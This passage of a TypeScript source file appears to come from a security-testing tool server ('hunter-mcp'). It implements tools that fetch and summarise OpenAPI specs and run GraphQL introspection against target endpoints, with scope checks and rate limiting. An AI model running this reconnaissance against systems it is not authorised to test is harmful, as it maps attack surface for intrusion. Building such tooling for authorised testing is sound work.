      if (!rest) {
        if (pos < lines.length && lines[pos].indent > indent) arr.push(parseBlock(lines[pos].indent));
        else arr.push(null);
      } else {
        const kv = splitKey(rest);
        if (kv) {
          // item de lista que é mapa: "- key: valor" + chaves seguintes no mesmo nível do item
          const obj: Record<string, unknown> = {};
          const itemIndent = indent + 2;
          if (kv.rest === "") obj[kv.key] = pos < lines.length && lines[pos].indent > itemIndent ? parseBlock(lines[pos].indent) : pos < lines.length && lines[pos].indent === itemIndent && !lines[pos].content.startsWith("- ") && lines[pos].content.startsWith("-") === false && splitKey(lines[pos].content) ? parseBlock(itemIndent) : null;
          else obj[kv.key] = parseScalar(kv.rest);
          while (pos < lines.length && lines[pos].indent === itemIndent && !lines[pos].content.startsWith("- ")) {
            const kv2 = splitKey(lines[pos].content);
            if (!kv2) break;
            pos += 1;
            if (kv2.rest === "") obj[kv2.key] = pos < lines.length && lines[pos].indent > itemIndent ? parseBlock(lines[pos].indent) : null;
            else obj[kv2.key] = parseScalar(kv2.rest);
          }
          arr.push(obj);
        } else arr.push(parseScalar(rest));
      }
    }
    return arr;
  };
  const parseMap = (indent: number): Record<string, unknown> => {
    const obj: Record<string, unknown> = {};
    while (pos < lines.length && lines[pos].indent === indent && !lines[pos].content.startsWith("- ")) {
      const kv = splitKey(lines[pos].content);
      if (!kv) {
        pos += 1;
        continue;
      }
      pos += 1;
      if (kv.rest === "") {
        if (pos < lines.length && lines[pos].indent > indent) obj[kv.key] = parseBlock(lines[pos].indent);
        else if (pos < lines.length && lines[pos].indent === indent && lines[pos].content.startsWith("-")) obj[kv.key] = parseList(indent);
        else obj[kv.key] = null;
      } else obj[kv.key] = parseScalar(kv.rest);
    }
    return obj;
  };
  return parseBlock(lines[0]?.indent ?? 0);
}

function resolveRef(doc: any, obj: any, depth = 0): any {
  if (!obj || typeof obj !== "object" || depth > 4) return obj;
  if (typeof obj.$ref === "string" && obj.$ref.startsWith("#/")) {
    let cur: any = doc;
    for (const seg of obj.$ref.slice(2).split("/")) {
      const key = seg.replace(/~1/g, "/").replace(/~0/g, "~");
      cur = cur?.[key];
    }
    if (cur !== undefined) {
      const { $ref: _ref, ...rest } = obj;
      return { ...resolveRef(doc, cur, depth + 1), ...rest };
    }
    return obj;
  }
  return obj;
}

const HTTP_METHODS = ["get", "post", "put", "patch", "delete", "head", "options", "trace"] as const;

function schemaType(schema: any): string | undefined {
  if (!schema) return undefined;
  if (schema.type) return Array.isArray(schema.type) ? schema.type.join("|") : String(schema.type);
  if (schema.$ref) return String(schema.$ref).split("/").pop();
  if (schema.items) return `${schemaType(schema.items) ?? "any"}[]`;
  if (schema.oneOf || schema.anyOf) return "oneOf/anyOf";
  if (schema.allOf) return "allOf";
  return undefined;
}

export const openapiParse = defineTool({
  name: "openapi_parse",
  description:
    "Lê uma especificação OpenAPI/Swagger (JSON ou YAML; URL, arquivo do workspace ou texto) e extrai a superfície da API: {title, version, openapi, baseUrls, counts:{paths,operations,schemas}, endpoints:[{method,path,summary,operationId,tags,security,parameters:[{name,in,required,type}],requestBody:{contentTypes},responses}], schemas, securitySchemes, errors/parseError?}. Use antes de testar APIs.",
  shape: {
    source: z.string().min(2).max(3000).describe("URL (http(s)://…/swagger.json), caminho no workspace, ou conteúdo JSON/YAML"),
    timeout_ms: z.number().int().positive().max(60_000).optional().describe("Timeout do download em ms (default 15000)"),
    max_endpoints: z.number().int().positive().max(2000).optional().describe("Máximo de endpoints retornados (default 300)"),
  },
  run: async (args) => {
    const src = args.source.trim();
    let text = src;
    let from = "text";
    if (/^https?:\/\//i.test(src)) {
      const sc = checkScope(src);
      if (!sc.allowed) return errorResult(sc.reason ?? "fora do escopo", { url: src, scope: sc.scope });
      try {
        const res = await politeFetch(src, { headers: { "user-agent": "hunter-mcp", accept: "application/json, application/yaml, text/yaml, */*" }, signal: AbortSignal.timeout(args.timeout_ms ?? 15_000) }, { maxWaitMs: 10_000 });
        noteResponse(src, res.status, res.headers.get("retry-after"));
        if (!res.ok) return errorResult(`openapi_parse: HTTP ${res.status} em ${src}`);
        text = await res.text();
        from = src;
      } catch (err) {
        return errorResult(`openapi_parse: falha ao baixar ${src}: ${err instanceof Error ? err.message : String(err)}`);
      }
    } else if (!/^[{[]/.test(src) && !/^\s*(openapi|swagger)\s*:/i.test(src) && !src.includes("\n")) {
      const res = resolveInsideWorkspace(src);
      if (!res.ok) return errorResult(`openapi_parse: ${res.error}`);
      try {
        text = fs.readFileSync(res.abs, "utf8");
        from = res.abs.replace(process.cwd(), ".").split("\\").join("/");
      } catch (err) {
        return errorResult(`openapi_parse: não foi possível ler ${src}: ${err instanceof Error ? err.message : String(err)}`);
      }
    }
    if (text.length > 6 * 1024 * 1024) return errorResult("openapi_parse: especificação grande demais (>6MB)");
    let doc: any;
    const errors: string[] = [];
    const json = parseJsonSafe(text);
    if (json !== undefined) doc = json;
    else {
      try {
        doc = parseYamlLite(text);
      } catch (e) {
        errors.push(`yaml-lite: ${e instanceof Error ? e.message : String(e)}`);
      }
      if (!doc || typeof doc !== "object" || !(doc.openapi || doc.swagger || doc.paths)) {
        // tenta PyYAML (imagem Docker tem) antes de desistir
        const py = whichCli("python3");
        if (py) {
          const dir = tmpDir("openapi");
          const f = path.join(dir, "spec.yaml");
          try {
            fs.writeFileSync(f, text);
            const out = await runCommand(`${shQuote(py)} -c 'import sys,json,yaml;print(json.dumps(yaml.safe_load(open(sys.argv[1],encoding="utf-8"))))' ${shQuote(f)}`, { timeoutMs: 15_000, maxBytes: 8 * 1024 * 1024 });
            const parsed = out.exitCode === 0 ? parseJsonSafe(out.stdout) : undefined;
            if (parsed && typeof parsed === "object") doc = parsed;
          } catch {
            /* mantém yaml-lite */
          } finally {
            rmSafe(dir);
          }
        }
      }
    }
    if (!doc || typeof doc !== "object" || (!doc.openapi && !doc.swagger && !doc.paths)) {
      return errorResult(`openapi_parse: não foi possível interpretar como OpenAPI/Swagger (JSON/YAML)${errors.length ? ` — ${errors.join("; ")}` : ""}`, { source: from });
    }
    const v3 = Boolean(doc.openapi);
    const servers: Array<{ url: string; description?: string }> = Array.isArray(doc.servers) ? doc.servers.map((s: any) => ({ url: String(s?.url ?? ""), description: s?.description })) : [];
    const baseUrls: string[] = v3
      ? servers.map((s) => s.url)
      : [typeof doc.host === "string" ? `${Array.isArray(doc.schemes) ? doc.schemes[0] ?? "https" : "https"}://${doc.host}${doc.basePath ?? ""}` : doc.basePath?.startsWith("/") ? doc.basePath : ""].filter(Boolean);
    const schemas = v3 ? Object.keys(doc.components?.schemas ?? {}) : Object.keys(doc.definitions ?? {});
    const securitySchemes = v3 ? Object.keys(doc.components?.securitySchemes ?? {}) : Object.keys(doc.securityDefinitions ?? {});
    const endpoints: any[] = [];
    const pathsObj = doc.paths && typeof doc.paths === "object" ? doc.paths : {};
    outer: for (const [p, pathItemRaw] of Object.entries(pathsObj)) {
      const pathItem = resolveRef(doc, pathItemRaw) as any;
      if (!pathItem || typeof pathItem !== "object") continue;
      for (const method of HTTP_METHODS) {
        const opRaw = pathItem[method];
        if (!opRaw || typeof opRaw !== "object") continue;
        const op = resolveRef(doc, opRaw);
        const paramsRaw: any[] = [...(Array.isArray(pathItem.parameters) ? pathItem.parameters : []), ...(Array.isArray(op.parameters) ? op.parameters : [])];
        const parameters = paramsRaw.map((pr) => resolveRef(doc, pr)).filter((x) => x && x.name).map((x) => ({ name: x.name, in: x.in, required: x.required === true, type: x.schema ? schemaType(x.schema) : x.type }));
        let requestBody: any;
        if (op.requestBody) {
          const rb = resolveRef(doc, op.requestBody);
          const content = rb?.content && typeof rb.content === "object" ? Object.keys(rb.content) : [];
          const firstContent: any = rb?.content ? Object.values(rb.content)[0] : undefined;
          requestBody = { required: rb?.required === true, contentTypes: content, schema: firstContent ? schemaType(firstContent.schema) : undefined };
        } else if (paramsRaw.some((x) => resolveRef(doc, x)?.in === "formData" || resolveRef(doc, x)?.in === "body")) {
          requestBody = { required: false, contentTypes: ["form/body (Swagger 2)"], schema: paramsRaw.map((x) => resolveRef(doc, x)).filter((x) => ["formData", "body"].includes(x?.in)).map((x) => x.name).filter(Boolean) };
        }
        const responses = op.responses && typeof op.responses === "object" ? Object.keys(op.responses) : [];
        endpoints.push({
          method: method.toUpperCase(),
          path: p,
          summary: op.summary ? String(op.summary).slice(0, 300) : undefined,
          operationId: op.operationId,
          tags: op.tags,
          security: op.security,
          parameters,
          ...(requestBody ? { requestBody } : {}),
          responses,
        });
        if (endpoints.length >= (args.max_endpoints ?? 300)) break outer;
      }
    }
    return jsonResult({
      source: from,
      title: doc.info?.title,
      version: doc.info?.version,
      description: doc.info?.description ? String(doc.info.description).slice(0, 500) : undefined,
      openapi: doc.openapi ?? doc.swagger,
      baseUrls: baseUrls.slice(0, 10),
      counts: { paths: Object.keys(pathsObj).length, operations: endpoints.length, schemas: schemas.length },
      endpoints,
      schemas: schemas.slice(0, 200),
      securitySchemes,
      ...(errors.length ? { errors } : {}),
      truncated: endpoints.length >= (args.max_endpoints ?? 300),
    });
  },
});

/* ------------------------------------------------------------------ */
/* graphql_introspect                                                  */
/* ------------------------------------------------------------------ */

const INTROSPECTION_QUERY = `query HunterIntrospection { __schema { queryType { name } mutationType { name } subscriptionType { name } types { kind name fields(includeDeprecated: true) { name args { name type { kind name ofType { kind name ofType { kind name } } } defaultValue } type { kind name ofType { kind name ofType { kind name } } } } inputFields { name type { kind name ofType { kind name } } } enumValues { name } possibleTypes { name } } directives { name locations } } }`;

function gqlType(t: any): string {
  if (!t) return "?";
  if (t.name) return t.kind === "LIST" ? `[${t.name}]` : t.name;
  if (t.kind === "LIST") return `[${gqlType(t.ofType)}]`;
  if (t.kind === "NON_NULL") return `${gqlType(t.ofType)}!`;
  return gqlType(t.ofType);
}

export const graphqlIntrospect = defineTool({
  name: "graphql_introspect",
  description:
    "Executa a query de introspecção GraphQL num endpoint e resume o schema: {url, ok, queryType, mutationType, counts:{types,queries,mutations}, queries:[{name,args,returns}], mutations:[...], types:[{name,kind}], directives, errors?}. Se a introspecção estiver desabilitada, retorna ok:false com os erros — bom sinal de hardening.",
  shape: {
    url: z.string().url().describe("Endpoint GraphQL (ex.: https://alvo/graphql)"),
    headers: z.record(z.string(), z.string()).optional().describe("Headers extras (Authorization, Cookie…)"),
    timeout_ms: z.number().int().positive().max(60_000).optional().describe("Timeout em ms (default 15000)"),
    max_fields: z.number().int().positive().max(2000).optional().describe("Máximo de queries+mutations listadas (default 300)"),
  },
  run: async (args) => {
    const sc = checkScope(args.url);
    if (!sc.allowed) return errorResult(sc.reason ?? "fora do escopo", { url: args.url, scope: sc.scope });
    try {
      const res = await politeFetch(
        args.url,
        {
          method: "POST",
          headers: { "content-type": "application/json", accept: "application/json", "user-agent": "hunter-mcp", ...(args.headers ?? {}) },
          body: JSON.stringify({ query: INTROSPECTION_QUERY, operationName: "HunterIntrospection" }),
          signal: AbortSignal.timeout(args.timeout_ms ?? 15_000),
        },
        { maxWaitMs: 10_000 },
      );
      noteResponse(args.url, res.status, res.headers.get("retry-after"));
      const text = await res.text();
      let json: any;
      try {
        json = JSON.parse(text);
      } catch {
        return jsonResult({ url: args.url, ok: false, status: res.status, error: `resposta não-JSON (HTTP ${res.status}): ${text.slice(0, 300)}` });
      }
      if (Array.isArray(json?.errors) && json.errors.length && !json.data?.__schema) {
        return jsonResult({ url: args.url, ok: false, status: res.status, errors: json.errors.slice(0, 10).map((e: any) => String(e.message ?? e).slice(0, 300)) });
      }
      const schema = json?.data?.__schema;
      if (!schema) return jsonResult({ url: args.url, ok: false, status: res.status, errors: json?.errors?.map((e: any) => String(e.message ?? e)) ?? ["sem __schema na resposta"] });
      const types: any[] = Array.isArray(schema.types) ? schema.types : [];
      const byName = new Map(types.map((t) => [t.name, t]));
      const summarize = (typeName?: string) => {
        const t = typeName ? byName.get(typeName) : undefined;
        return (Array.isArray(t?.fields) ? t.fields : []).map((f: any) => ({ name: f.name, args: (f.args ?? []).map((a: any) => ({ name: a.name, type: gqlType(a.type), default: a.defaultValue ?? undefined })), returns: gqlType(f.type) }));
      };
      const maxFields = args.max_fields ?? 300;
      const queries = summarize(schema.queryType?.name).slice(0, maxFields);
      const mutations = summarize(schema.mutationType?.name).slice(0, maxFields);
      const publicTypes = types
        .filter((t) => !String(t.name).startsWith("__") && !["QUERY", "MUTATION", "SUBSCRIPTION"].includes(String(t.name)))
        .map((t) => ({ name: t.name, kind: t.kind }))
        .filter((t) => !["String", "Int", "Float", "Boolean", "ID"].includes(t.name));
      return jsonResult({
        url: args.url,
        ok: true,
        status: res.status,
        queryType: schema.queryType?.name,
        mutationType: schema.mutationType?.name,
        subscriptionType: schema.subscriptionType?.name,
        counts: { types: publicTypes.length, queries: queries.length, mutations: mutations.length },
        queries,
        mutations,
        types: publicTypes.slice(0, 300),
        directives: (schema.directives ?? []).map((d: any) => ({ name: d.name, locations: d.locations })),
        ...(Array.isArray(json.errors) && json.errors.length ? { errors: json.errors.slice(0, 5).map((e: any) => String(e.message ?? e)) } : {}),
      });
    } catch (err) {
      return errorResult(`graphql_introspect falhou em ${args.url}: ${err instanceof Error ? err.message : String(err)}`, { url: args.url });
    }
  },
});

export const ANALYSIS_TOOLS = [cveIntel, jwtAnalyze, encodeDecode, hashIdentify, payloads, openapiParse, graphqlIntrospect];
